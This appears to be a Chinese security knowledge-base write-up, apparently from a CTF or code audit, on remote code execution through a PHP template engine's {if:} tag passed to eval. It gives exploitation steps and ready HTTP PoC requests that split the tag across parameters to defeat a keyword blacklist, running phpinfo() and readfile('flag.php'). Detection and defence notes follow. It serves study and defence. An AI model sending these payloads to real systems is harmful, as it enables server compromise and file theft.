---
id: web-php-rce-template-parseif-eval-placeholder-reassembly
title: PHP 模板引擎 {if:} 标签 eval 注入：过滤在前、占位符替换在后，多参数拆词绕过关键词黑名单与 20 字符限制
type: scenario
domain: web
path: web/php/rce
technique: php-template-parseif-eval-placeholder-reassembly
tags:
- php
- template
- eval
- rce
- waf-bypass
- blacklist
- code-audit
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1250
  verified_at: '2026-12-14T13:06:52+08:00'
  notes: 已对照原文源码图核对 parseIf eval、RemoveXSS 过滤时序与占位符拆词 payload；PoC 与原文一致
url: /docs/web/php/rce/web-php-rce-template-parseif-eval-placeholder-reassembly/
draft: false
kb_aliases:
- parseIf eval 注入
- 模板 {if:} 标签代码执行
- RemoveXSS 关键词绕过
- 多参数占位符拼接绕过
- 20 字符长度限制绕过
---

## 一句话结论

自研模板引擎的 `parseIf()` 用正则 `{if:(.*?)}(.*?){end if}` 截取内容后拼进 `eval` 执行；虽然入口对 `content`、`searchnum`、`type`、`typename` 做了 RemoveXSS 关键词过滤并截断到 20 字符，但过滤发生在模板占位符替换之前，把 `{if:` 拆到多个参数、经 `{haha:type}` 等占位符在模板中重新拼合，即可绕过黑名单与长度限制执行任意 PHP 代码。

## 原理

- **sink**：`parseIf($content)` 匹配 `{if:(.*?)}(.*?){end if}`，把捕获的表达式拼成 `eval("if(" . $strIf . ") { $ifFlag=true; } else { $ifFlag=false; }")`，用户可控内容进入 eval。
- **入口链**：`index.php` 从 `$GLOBALS['GLOBALS']['content']` 取值，经 `preg_match('/<search>(.*?)<\/search>/', $c, $m)` 截出 `<search>` 内内容作为 `$searchword`，非空则调用 `parse_again($searchword)`；全局 `common.php` 对 GET/POST/COOKIE 做键名过滤（禁止 `_GET`、`_POST`、`GLOBALS`）后执行变量覆盖，使请求参数变成全局变量。
- **过滤与替换的时序缺陷**：`parse_again()` 先对 `searchword`、`searchnum`、`type`、`typename` 各做 `substr(RemoveXSS($x),0,20)`，再依次用 `str_replace('{haha:searchword}', $searchword, $template_html)`、`{haha:searchnum}`、`{haha:type}`、`{haha:typename}` 替换模板占位符，最后 `parseIf($template_html)`。过滤在替换之前，且按参数分别进行，替换后拼接出的完整标签不再经过任何检查。
- **绕过构造**：`content=<search>{i{haha:type}</search>` 中的 `{haha:type}` 不是 `if:` 关键词，可通过 RemoveXSS；`type=f:phpinfo()}` 替换后与原 `{i` 拼成 `{if:phpinfo()}`。同理 `searchnum={end if}` 补齐闭合标签。模板中占位符相邻/同段，使拼合后的 `{if:...}{end if}` 被 parseIf 匹配。
- **长度限制绕过**：每个参数都被截到 20 字符，但完整 payload 由 3–4 个参数在模板中拼接而成，单参数长度可控制在 20 以内；需要更长代码时继续用 `{haha:typename}` 拆词。
- **成立边界**：模板文件包含这些占位符且替换后能形成完整 `{if:...}{end if}`；RemoveXSS 黑名单含 `if:` 等关键词但不拦 `{`、`}` 与占位符；PHP 的 `readfile` 等函数未被 disable_functions 禁用。

## 触发条件

- 使用该自研模板解析器的 PHP 应用，`content` 参数经 `<search>...</search>` 进入 `parse_again`。
- `common.php` 变量覆盖生效，使 `searchnum`、`type`、`typename` 等参数可注入 `parse_again` 的全局变量。
- RemoveXSS 在占位符替换前执行，且模板中存在 `{haha:*}` 占位符。

## 利用步骤

1. 传 `?content=<search>123</search>` 确认进入 `parse_again`（页面有模板输出）。
2. 直接传 `{if:phpinfo()}` 会被 RemoveXSS 破坏，改为拆分传参：
   `?content=<search>{i{haha:type}</search>&searchnum={end%20if}&type=f:phpinfo()}`
3. 响应出现 phpinfo 即确认代码执行；检查 disable_functions 是否禁用目标函数。
4. 读文件：`?content=<search>{i{haha:type}</search>&searchnum={end%20if}&type=f:rea{haha:typename}&typename=dfile(%27flag.php%27)`
   其中 `type` 与 `typename` 拼接成 `f:readfile('flag.php')`，与 `{i` 合成 `{if:readfile('flag.php')}`。
5. 需要更长表达式时继续增加参数/占位符拆分点。

## PoC

```http
GET /?content=<search>{i{haha:type}</search>&searchnum={end%20if}&type=f:phpinfo() HTTP/1.1
Host: target
```

```http
GET /?content=<search>{i{haha:type}</search>&searchnum={end%20if}&type=f:rea{haha:typename}&typename=dfile(%27flag.php%27) HTTP/1.1
Host: target
```

## 变体与关联

- 若 RemoveXSS 也过滤占位符或 `{`/`}`，可尝试其他模板标签、大小写、注释或编码变形。
- 本质是“过滤与拼接/解码的时序颠倒”：任何先过滤后拼接、先转义后解码的模板引擎都可能出现同类绕过。
- 与 SSTI 的通用思路一致：确认模板语法后，寻找能进入表达式/语句位置的标签（if、foreach、include 等）。

## 检测与防御

- 检测：审计模板引擎中 `eval`/`assert` 与正则截取用户内容组合的代码；日志关注 `{if:`、`{haha:`、`<search>` 等模板标签特征。
- 防御：模板表达式不使用 eval，改用受限的表达式求值器；过滤应在最终拼接后的字符串上做白名单校验；对模板标签语法做转义，禁止用户输入包含 `{`/`}`；禁用危险函数并开启 open_basedir。
